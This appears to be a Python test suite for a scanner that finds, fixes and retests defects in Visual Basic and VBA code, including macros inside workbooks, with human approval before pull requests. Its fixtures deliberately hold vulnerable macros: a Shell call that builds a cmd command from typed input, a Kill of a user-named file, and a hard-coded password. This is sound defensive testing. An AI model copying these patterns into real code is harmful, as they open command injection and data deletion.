    bad("fix that adds a new defect", ["Nothing new"], {SOURCE: GOOD + '\nPublic Sub Clean_()\n    On Error Resume Next\n    Kill InputBox("File")\nEnd Sub\n'})
    bad("fix with no explanation for the reviewer", ["Explained briefly"], {SOURCE: GOOD}, fix={"undo": ""})
    both = {SOURCE: GOOD.replace(*SAFE_SPEED)}
    code, blocked, text, out = r.check(both, f"{r.command},{r.speed}", {"shared_cause": "Input is used before anybody looks at it", "proof": None, "proofs": {r.command: "CommandProof.bas", r.speed: "SpeedProof.bas"}})
    expect("one shared-cause fix retests every finding", code == 0 and text.count("Defect stopped after") == 2, text)
    code, text = tool("fix_pr", "package", "--repo", r.root, "--out", ready)
    expect("without GitHub it writes a patch and a decision form", code == 0 and os.path.exists(os.path.join(ready, "fix.patch")) and os.path.exists(os.path.join(ready, "decision.json")), text)
    part = lambda text: text.split('"\n', 1)[1]
    excel = lambda text: make_office.book({"A": ({"A1": 5}, {})}, macros=make_office.vba_project({"ThisWorkbook": ("", "Document", b""), "Pump": (part(text), "Module", b"")}))
    os.makedirs(os.path.join(d, "excel"))
    x = Repo(os.path.join(d, "excel"))
    x.git("rm", "-q", SOURCE)
    write(x.root, {"Plant.xlsm": excel(APP[SOURCE])})
    x.commit("workbook")
    here = next(f["fingerprint"] for f in scan.scan(x.root)["findings"] if f["rule"] == "VB-CMD-01")
    code, blocked, text, out = x.check({"Plant.xlsm": excel(GOOD)}, here, {"regression_command": None, "no_regression_tests_reason": "the workbook has no tests"})
    with open(os.path.join(out, "evidence.json")) as fh:
        diff = json.load(fh)["diff"]
    expect("a fix of a macro inside of a workbook is retested, and shown line by line", code == 0 and "+    device = CStr(cell.Value)" in diff, text + diff)
    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), GitHub)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    env = {"GITHUB_API_URL": f"http://127.0.0.1:{server.server_port}", "GH_TOKEN": "t", "NO_PROXY": "*"}
    subprocess.run(["git", "init", "-q", "--bare", os.path.join(d, "remote.git")], check=True)
    r.git("remote", "add", "origin", os.path.join(d, "remote.git"))
    r.git("push", "-q", "origin", "main")
    ask = ("open", "--repo", r.root, "--out", ready, "--github", "o/r")
    code, text = tool("fix_pr", *ask, "--send", env=env)
    expect("a public repository is refused", code == 1 and "Not sent" in text and not GitHub.posts, text)
    GitHub.private = True
    code, text = tool("fix_pr", *ask, "--send", env=env)
    expect("a private one gets the pull request, for a person to decide", code == 0 and len(GitHub.posts) == 1 and "Waiting for a person" in text, text)
    server.shutdown()
    track = os.path.join(WORKFLOW, "poam-and-traceability", "scripts", "tracker.py")
    db = os.path.join(d, "p.db")
    run("PY", track, "--db", db, "init", "--project", "T")
    code, text = run("PY", track, "--db", db, "import", os.path.join(ready, "evidence.json"), "--by", "skill", "--agent", "--why", "It is my part of the plan", "--model", "Model A 1", "--session", "s1")
    expect("the POA&M takes the finding and its proposed fix", code == 0 and "awaiting_decision" in run("PY", track, "--db", db, "list")[1], text)
    ids = run("PY", track, "--db", db, "decide", "1", "approve", "--by", "Ana") and run("PY", track, "--db", db, "plan", "1", "--fix-by", "ai", "--found-in", "test", "--fix-in", "test", "--by", "Ana")
    for f in ("CommandProof.bas", "Stand_Range.cls", "fix.json"):
        shutil.copy(os.path.join(r.kit, f), ready)
    write(ready, {"fix.json": json.dumps(dict(FIX, regression_command=r.test))})
    retest = f"{sys.executable} {os.path.abspath(SCRIPTS)}/fix_pr.py check --repo {{repo}} --base {{base}} --head {{head}} --fingerprint {{ids}} --fix {{dir}}/fix.json --out {{out}}"
    # sending the pull request adds its address to the evidence, so the person approves that version
    code, text = run("PY", os.path.join(WORKFLOW, "approved-fix-remediation", "scripts", "remediate.py"), "--db", db, "apply", "--repo", r.root, "--evidence", os.path.join(ready, "evidence.json"), "--out", os.path.join(d, "rem"), "--by", "fixer", "--model", "Model A 1", "--session", "s1", "--why", "A person approved these fixes", "--retest", retest)
    expect("after approval the remediation skill applies and retests the fix", code == 0 and "retest passed" in text, text + ids[1])


def connections(d):
    write(d, {"src/Decoder.bas": "Option Explicit\nPublic Function Take(ByVal list As Variant, ByVal n As Long) As Long\n    Take = list(n)\nEnd Function\nPublic Function Lonely(ByVal level As Double) As Boolean\n    Lonely = (level = 0.1 + 0.2)\nEnd Function\n",
              "src/Reader.bas": "Option Explicit\nPrivate Declare PtrSafe Function drvSend Lib \"plcdrv.dll\" (ByVal n As Long) As Long\nPublic Sub ModbusRead()\n    Dim list(1 To 4) As Long\n    Dim n As Long\n    n = CLng(InputBox(\"Register\"))\n    MsgBox Take(list, n)\n    If drvSend(n) = 0 Then MsgBox \"no answer\"\nEnd Sub\nPublic Function Other(ByVal level As Double) As Boolean\n    Other = (level = 0.1 + 0.2)\nEnd Function\n"})
    out = os.path.join(d, "conn")
    code, text = tool("connect", d, "--out", out)
    with open(os.path.join(out, "connections.json")) as fh:
        r = json.load(fh)
    rows = {(os.path.basename(x["finding"]["file"]), x["finding"]["rule"]): x for x in r["fix_order"]}
    use, lone = rows.get(("Decoder.bas", "VB-COL-01")), rows.get(("Decoder.bas", "VB-NUM-05"))
    expect("the path from typed text to the defect is shown, through a call", use and [os.path.basename(x.split(":", 1)[0]) for x in use["path_from_outside"] or []] == ["Reader.bas", "Decoder.bas"], (use, sorted(rows)))
    expect("reachable first, unreachable later", use and lone and use["order"] < lone["order"], sorted(rows))
    expect("the same mistake in two places is one shared cause", any(g["kind"] == "repeated pattern" for g in r["groups"]), r["groups"])
    expect("the protocol and the DLL below are named", "modbus-tcp" in r["protocols"] and any("plcdrv" in x.get("calls_into", "") for x in r["other_languages"]), (r["protocols"], r["other_languages"]))
    needs = {n["capability"] for x in r["fix_order"] for n in x["next_skills"]}
    expect("deeper testing and the second look are named", {"verification:independent", "orchestration:traceability"} <= needs, needs)
    here = project(d, "old_project")
    for n in os.listdir(SAMPLES):
        if n.endswith(SOURCES):
            shutil.copy(os.path.join(SAMPLES, n), here)
    code, text = tool("connect", here, "--out", os.path.join(d, "conn2"))
    with open(os.path.join(d, "conn2", "connections.json")) as fh:
        all_ = json.load(fh)["fix_order"]
    expect("leaks, waiting and blocked screens go on to a test under load and over time", any(n["capability"] == "operational-test:evaluation" for x in all_ for n in x["next_skills"] if x["finding"]["rule"].startswith(("VB-RES", "VB-OBJ", "VB-EVT"))))
    expect("intrusive testing goes to dynamic-testing", any(n["capability"].startswith("intrusive") for x in all_ for n in x["next_skills"]) and all(n["skill"] == "dynamic-testing" for x in all_ for n in x["next_skills"] if n["capability"].startswith("intrusive")))
    expect("secrets and hidden code come first, quality comes last", all_[0]["tier"] == 1 and all_[-1]["tier"] >= 6, (all_[0], all_[-1]))
    with open(CATALOG) as fh:
        expect("the catalog lists this skill, so other skills can call it", any("defect-testing:vba" in s["capabilities"] for s in json.load(fh)["skills"]))
    code, text = tool("interfaces", SAMPLES)
    expect("interfaces are listed with the checks that are not seen", all(x in text for x in ("web address", "keyboard", "NOT SEEN", "plant value", "Declare", "macro that starts by itself", "database")), text)


def anywhere(d):
    src = os.path.join(d, "station")
    write(src, {"Main.bas": "Option Explicit\n"})
    shutil.make_archive(os.path.join(d, "fw"), "zip", src)
    code, text = tool("intake", os.path.join(d, "fw.zip"), "--out", os.path.join(d, "work"))
    expect("an archive becomes a private work copy", code == 0 and os.path.exists(os.path.join(d, "work", "Main.bas")) and os.path.isdir(os.path.join(d, "work", ".git")), text)
    p = subprocess.run([sys.executable, os.path.join(SCRIPTS, "intake.py"), "-", "--out", os.path.join(d, "pasted")], input="Option Explicit\n", capture_output=True, text=True)
    expect("pasted code works too", p.returncode == 0 and os.path.exists(os.path.join(d, "pasted", "Pasted.bas")), p.stderr)
    u = vbmodel.parse("A.bas", "Option Explicit\n", "vba")
    expect("a project without anything to find is not an error", scan.scan(src)["findings"] == [] and vbflow.Project([u]) is not None)


def scan_line(root, f):
    with open(os.path.join(root, f["file"]), encoding="cp1252", errors="replace") as fh:
        return fh.read().split("\n")[f["line"] - 1]


def training(d):
    """Tested findings of every kind of file become training records with the right procedure."""
    code = os.path.join(d, "code")
    for n in os.listdir(SAMPLES):
        if n.endswith(SOURCES):
            write(code, {n: open(os.path.join(SAMPLES, n), "rb").read()})
    macro = "Sub Go\u00df()\n    Dim password As String\n    password = \"plant4711\"\n    Shell \"cmd /c copy \" & InputBox(\"File\")\nEnd Sub\n"
    parts = make_office.vba_project({"ThisWorkbook": ("", "Document", b""), "Module1": (macro, "Module", b"")})
    write(code, {"old.bas": macro.encode("cp1252"), "book.xlsm": make_office.book({"Data": ({"A1": 5, "B1": "#REF!"}, {})}, macros=parts)})
    tested, count = [], collections.Counter()
    for f in scan.scan(code)["findings"]:                       # the first two findings of each file have an answer
        tested.append({"finding": f, "result": "confirmed" if f["rule"] in scan.HIDE else ("confirmed", "not_reproduced", "inconclusive")[count[f["file"]] % 3]})
        count[f["file"]] += 1
    write(d, {"results.json": json.dumps({"results": tested})})
    out = os.path.join(d, "training.jsonl")
    code_, text = run("PY", os.path.join(HERE, "..", "variants", "ml", "export_training.py"), "--results", os.path.join(d, "results.json"), "--code", code, "--out", out)
    rows = [json.loads(x) for x in open(out, encoding="utf-8")] if code_ == 0 else []
    name = lambda r: r["id"].split(":")[0]
    known = [t["finding"] for t in tested if t["result"] != "inconclusive"]
    want = {f["file"] for f in known if f["file"] != "book.xlsm"}
    expect("training data holds modules, classes, forms, scripts, pages, .NET code and macros of Office files", code_ == 0 and {name(r) for r in rows} == want and {os.path.splitext(n)[1] for n in want} >= set(SOURCES) and any(n.startswith("book.xlsm!") for n in want), text + str(sorted(want ^ {name(r) for r in rows})))
    expect("each tested finding in code is there once, with its answer", sum(len(r["checks"]) + len(r["rejected_checks"]) for r in rows) == sum(f["file"] != "book.xlsm" for f in known) and all(r["defect"] == bool(r["checks"]) for r in rows), text)
    whole = {(f["file"], f["scope"]) for f in known if f["scope_lines"] and not f["file"].endswith((".asp", ".hta")) and "<" not in f["scope"]}
    odd = [r["id"] for r in rows if tuple(r["id"].split(":", 1)) in whole and not re.search(r"(?im)^\s*End (Sub|Function|Property|Operator)\b", r["code"])]
    expect("a record of a procedure reaches from its first to its last line", rows and not odd, odd)
    expect("each record names its kind of Visual Basic", {r["language"] for r in rows} == {"visual basic 6", "vba", "vbscript", "visual basic .net"}, {r["language"] for r in rows})
    expect("a file with letters of an old code page is read, and its password is left out", any(name(r) == "old.bas" and "Go\u00df" in r["code"] and "secret removed" in r["code"] for r in rows) and all("plant4711" not in r["code"] for r in rows if name(r) == "old.bas" or name(r).startswith("book")), [r for r in rows if name(r) == "old.bas"])
    hidden = {(f["file"], scan_line(code, f)) for f in known if f["rule"] in scan.HIDE and "!" not in f["file"] and f["file"].endswith(SOURCES)}
    shown = [(n, x) for n, x in hidden for r in rows if name(r) == n and x in r["code"].split("\n")]
    expect("no line with a secret of any kind that the scanner hides is in the training data", {"VB-NET-09", "VB-PRT-11"} <= {f["rule"] for f in known} and hidden and not shown, shown or sorted({f["rule"] for f in known if f["rule"] in scan.HIDE}))
    expect("tested findings in cells are counted and left out", "are not in code" in text, text)


if __name__ == "__main__":
    want = sys.argv[1:]
    for part in (detection, reading, surface_check, proofs, fixes, connections, anywhere, training):
        if want and part.__name__ not in want:
            continue
        with tempfile.TemporaryDirectory() as folder:
            part(folder)
    count = collections.Counter(checks)
    print(f"{count[True]} of {len(checks)} checks passed")
    sys.exit(0 if all(checks) else 1)
